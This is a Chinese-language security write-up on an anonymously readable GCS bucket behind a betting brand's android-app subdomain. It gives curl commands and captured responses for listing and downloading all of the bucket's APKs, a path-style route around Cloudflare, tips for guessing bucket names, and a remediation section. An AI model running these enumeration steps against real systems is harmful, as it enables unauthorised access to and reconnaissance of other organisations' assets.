# Android 分发子域域名型 GCS 桶：零凭据匿名 ListBucket + GetObject 全量 APK

## 摘要
`android-app.<brand>.com` 这类移动端分发子域，很常见的落地方式是**域名型 GCS 桶**——bucket 名就等于完整 host，
桶 ACL 里给了 `allUsers` 的 `storage.objects.list` + `storage.objects.get`。
区别于此前提到的「CF 前置 403、需 path-style 绕行」的形态：本类 host 前台直连就返回 `HTTP/2 200` +
`content-type: application/xml` + `x-goog-metageneration`，正文是 `ListBucketResult`，
`<Name>` 与请求 host 完全一致。零 Cookie、零 Authorization、零签名即可列举并下载桶内全部 APK。
`https://storage.googleapis.com/<bucket>/` 的 path-style 入口同样 200，可作为完全绕开 Cloudflare 的独立验证通道。

### 与同族条目的区别
- 同族：`gcs-hl-premierbet-bucket-anon-list-get-spa-build-artifacts-2`（hl 桶）——前台被 CF 统一 403（4550B），
  靠 path-style 才拿到桶；泄露对象是 22 国 SPA 构建产物（esm.js / package.json / project.json）。
- 本条：前台未受限，`GET /` 直接拿到 XML；对象是 APK 安装包；产出是**移动端二进制**与**未公开姊妹品牌清单**。
- 手法同源（域名型桶 + path-style 兜底），资产与影响面不同，故单独立条。

## 入口
```
https://android-app.<brand>.com/                                  # 前台，直连即桶根（本例 200 XML）
https://android-app.<brand>.com/?prefix=&delimiter=/             # 取目录维度
https://storage.googleapis.com/android-app.<brand>.com/           # path-style 等价入口（绕 CF 用）
https://storage.googleapis.com/android-app.<brand>.com/<Key>      # 对象直读
```

## 前置条件
- 零凭据，公网可达 443，全程只读 GET。
- 本机有系统代理时一律 `--noproxy '*'`。
- 桶名 = host（域名型桶）。子域来源：subfinder / crt.sh / certspotter / subdomain.center / hackertarget 被动枚举，
  或按品牌猜常见命名 `android-app` / `ios-app` / `apps` / `apk` / `download` / `mobile-app` / `static-app`。

## 步骤

### 0) 定性一发
```bash
curl -s --noproxy '*' -D - 'https://android-app.<brand>.com/' | head -c 400
```
实测回显（节选）：
```
HTTP/2 200
content-type: application/xml
x-goog-metageneration: 3
server: cloudflare

<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>android-app.<brand>.com</Name><Prefix></Prefix><Marker></Marker>
  <IsTruncated>false</IsTruncated>
  <Contents><Key>guineegames.apk</Key><Generation>1717569373453235</Generation>…
```
`server: cloudflare` 与「被 CF 拦」是两件事——这里 CF 只做前置、没套托管规则，XML 原样回来了。

### 1) 提对象清单
```bash
curl -s --noproxy '*' 'https://android-app.<brand>.com/' | grep -o '<Key>[^<]*</Key>'
# 本例 5 个：guineegames.apk / mercurybet.apk / nairabet.apk / premierbet.apk / sba.apk
# Size 3535963 ~ 3986122 字节
```

### 2) 结构维度
```bash
curl -s --noproxy '*' 'https://android-app.<brand>.com/?prefix=&delimiter=/'
# 200、2193B、<Prefix></Prefix>，无 <CommonPrefixes> → 桶顶平铺，所有对象都在根
```

### 3) path-style 通道（独立验证 / 绕 CF）
```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://storage.googleapis.com/android-app.<brand>.com/'
# 200 —— 同一桶，与 CF 规则无关
```

### 4) 下载并校验
```bash
B=https://storage.googleapis.com/android-app.<brand>.com
for k in $(curl -s --noproxy '*' "$B/" | grep -o '<Key>[^<]*' | sed 's/<Key>//'); do
  curl -s --noproxy '*' -o "$k" "$B/$k"; done
file *.apk      # 应为 "Android package (APK)"
unzip -l premierbet.apk | head    # 应见 META-INF/、classes*.dex
```

### 5) 阴性对照
```bash
for b in android-app.<brand>.com ios-app.<brand>.com apk.<brand>.com; do
  curl -s --noproxy '*' "https://storage.googleapis.com/$b/?max-keys=1" | head -c 80; echo; done
# 不存在 → 404 <Code>NoSuchBucket</Code>（XML），不是 403 也不是 200
```

## 判据
| 观察 | 判定 |
|---|---|
| 200 + `application/xml` + `<ListBucketResult>`，`<Name>` == 请求 host | 匿名 ListBucket 成立 |
| 有 `<Contents><Key>/<Generation>/<Size>` 实体 | 对象清单与大小可得 |
| `?delimiter=/` 无 `<CommonPrefixes>` | 桶顶平铺，`/<Key>` 直取 |
| `storage.googleapis.com/<bucket>/` 也 200 | path-style 通道成立 |
| 404 `<Code>NoSuchBucket</Code>` | 桶不存在（阴性） |
| 403 `<Code>AccessDenied</Code>` | list 关；改已知键试 get |
| HTML 首页 / 4550B CF 「Attention Required!」 | 是 CF 前端或 CDN 回落，换 path-style 再判 |

## 常见失败原因
1. 只测前台就判死（或被 200 的 HTML 骗了）：必须看 `content-type` 与 `<Name>`。
2. 走系统代理，XML 被改写 → `--noproxy '*'`。
3. 把 `?policy` 当桶策略泄露：GCS 当 list 参数处理，回的是键列表。
4. 用 `?list-type=2`：该桶走 XML v1，用 `prefix` / `delimiter` / `marker`。
5. 泛解析/CNAME 到 CDN 返回 200 HTML，误当桶 —— 阴性对照必做。
6. 下载后没 `file` 校验，把错误页当 APK 送进逆向工具。

## 影响与定级
- 匿名列举 + 下载全部现役 APK（本例 5 个 / 3.5–4.0MB）。
- 桶内文件名即品牌清单，本例暴露 4 个未在主域导航公开的姊妹品牌（mercurybet / nairabet / sba / guineegames），
  可据此扩资产面，并把同一套域名型桶命名规则套到这些品牌上。
- 定级 low：只读、对象为可分发的安装包本体；风险在下游（APK 逆向出接口与硬编码密钥、姊妹品牌扩线）。
- 只读口径，未测 PUT/DELETE。

## 修复
- 桶 IAM 移除 `allUsers storage.objects.list`；分发只给对象级 `get`，或私有桶 + 签名 URL / CDN 回源。
- 别把 Cloudflare 当前置当边界：`storage.googleapis.com` 的 path-style 入口独立于 CF 规则，必须在桶侧收紧。
- 分发目录不要用可列举的根，构建产物加随机前缀、不保留发布元数据，APK 文件名去掉内部品牌代号。